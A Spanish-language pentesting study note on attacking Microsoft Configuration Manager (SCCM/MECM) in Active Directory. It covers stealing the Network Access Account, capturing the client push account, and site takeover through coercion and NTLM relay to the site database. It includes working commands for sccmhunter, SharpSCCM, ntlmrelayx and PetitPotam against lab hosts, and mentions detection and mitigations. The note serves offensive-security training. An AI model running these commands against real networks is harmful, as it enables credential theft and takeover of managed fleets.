---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: "SCCM/MECM como superficie de ataque: robo de la NAA y del client push account, site takeover por relay y la taxonomía de Misconfiguration Manager"
Fecha de actualización: 2026-11-22
Nota previa: "[[51 - MSSQL en Active Directory]]"
Nota siguiente: "[[53 - Detección y OPSEC de MSSQL y SCCM]]"
Area: "[[AD MSSQL y SCCM.base|MSSQL y SCCM]]"
---
---

<mark style="background: #ADCCFFA6;">`Microsoft Configuration Manager` (MECM, antes SCCM) gestiona el despliegue de software y parches a miles de equipos</mark>. Esa posición privilegiada —cuentas con acceso a todo el parque, credenciales almacenadas, un servidor que todos obedecen— lo convierte en una de las superficies de escalada más jugosas de un AD empresarial, y una que CRTO (v2) cubre. Es territorio relativamente nuevo: la investigación madura (el proyecto **Misconfiguration Manager** de SpecterOps) es de 2023-2024.

# La taxonomía: CRED, RECON, ELEVATE, TAKEOVER

Misconfiguration Manager ordena los ataques en familias, que es como conviene pensarlos:

| Familia | Objetivo | Ejemplo |
| --- | --- | --- |
| **RECON** | Descubrir la jerarquía SCCM | Localizar el *Management Point* (MP), el *site server*, la site database |
| **CRED** | Robar credenciales que SCCM guarda | La **Network Access Account** (NAA), el *client push account* |
| **ELEVATE** | Escalar privilegios | NTLM relay del client push a un host |
| **TAKEOVER** | Comprometer la jerarquía entera | Relay del site server a la base de datos → `db_owner` → control total |

# CRED — robar la Network Access Account

<mark style="background: #FFB86CA6;">La NAA es una cuenta de dominio que los clientes usan para acceder a contenido antes de autenticarse</mark> — y SCCM la distribuye a los clientes en sus políticas. El ataque clásico: **registra un dispositivo falso** (o usa uno comprometido), pide su política al MP y extrae la NAA cifrada (recuperable con DPAPI local):

```shell-session
# sccmhunter (Linux): recon + harvest de la jerarquía y credenciales
$ python3 sccmhunter.py find -u forend -p Klmcargo2 -d inlanefreight.local -dc-ip 172.16.5.5
$ python3 sccmhunter.py http -u forend -p Klmcargo2 -d inlanefreight.local  # policies / NAA
```

```powershell
# SharpSCCM (Windows): solicita la política y extrae secretos
.\SharpSCCM.exe get secrets
```

> [!warning]+ El cambio de 2026 que mueve el foco al client push account
> <mark style="background: #FF5582A6;">**MECM 2509** (2026) eliminó el modo **HTTP-only**</mark>: bajo los modos restantes (HTTPS y *Enhanced HTTP*) el blob de la NAA **ya no se entrega** al cliente de forma recuperable. En entornos actualizados, el robo clásico de la NAA deja de funcionar. El foco se desplaza al **client push account**: si el *client push installation* está activo, coaccionas al site server para que intente instalar el cliente en tu host y **capturas/relayas** la autenticación de esa cuenta (que suele ser admin local de todo el parque). Verifica la versión de MECM antes de dar por muerta la NAA — hay muchísimos entornos sin actualizar.

# TAKEOVER — relay al site database

El ataque de impacto total: <mark style="background: #8000E1A6;">el **site server** (cuenta de máquina) es `db_owner` en la base de datos del sitio (MSSQL)</mark>. Si coaccionas al site server a autenticarse y **relayas** esa autenticación a su MSSQL, obtienes `db_owner` → control de la jerarquía SCCM → despliegue de código a cualquier equipo gestionado. Variantes (TAKEOVER-1…9) relayan al SMS Provider, al AdminService, a ADCS o a un site server pasivo de alta disponibilidad.

```shell-session
# Coerción del site server + relay a la site database (impacket)
$ impacket-ntlmrelayx -t 'mssql://SITEDB.inlanefreight.local' -smb2support -i
$ python3 PetitPotam.py <attacker-ip> <site-server-ip>   # coacción
```

Como en ADCS y RBCD, el patrón es **coerción → relay** ([[47 - Vulnerabilidades bleeding-edge]]); SCCM añade un destino nuevo (la base de datos del sitio) de altísimo valor.

# CMPivot y despliegue

Con acceso a la consola o a la AdminService, <mark style="background: #FFB8EBA6;">**CMPivot** ejecuta consultas (y, por extensión, acciones) en tiempo real sobre los clientes</mark>, y el despliegue de aplicaciones/scripts permite empujar código a colecciones enteras — el equivalente SCCM del abuso de GPO, pero con el alcance de todo el parque gestionado.

> [!warning]+ Detección y OPSEC
> El registro de un dispositivo falso, la solicitud de políticas anómala y, sobre todo, la coerción del site server dejan rastro; el relay a MSSQL y el despliegue masivo son muy visibles. La telemetría y las mitigaciones (firmar/EPA para matar el relay, acotar el client push account, PKI en vez de NAA) están en [[53 - Detección y OPSEC de MSSQL y SCCM]].
>
> Fuentes: [Misconfiguration Manager (SpecterOps)](https://github.com/subat0mik/Misconfiguration-Manager), [sccmhunter](https://github.com/garrettfoster13/sccmhunter), [SharpSCCM](https://github.com/Mayyhem/SharpSCCM), [MECM 2509 / client push capture](https://www.subnetzero.net/2026/03/mecm-client-push-credential-capture/). Coerción y relay en [[47 - Vulnerabilidades bleeding-edge]].
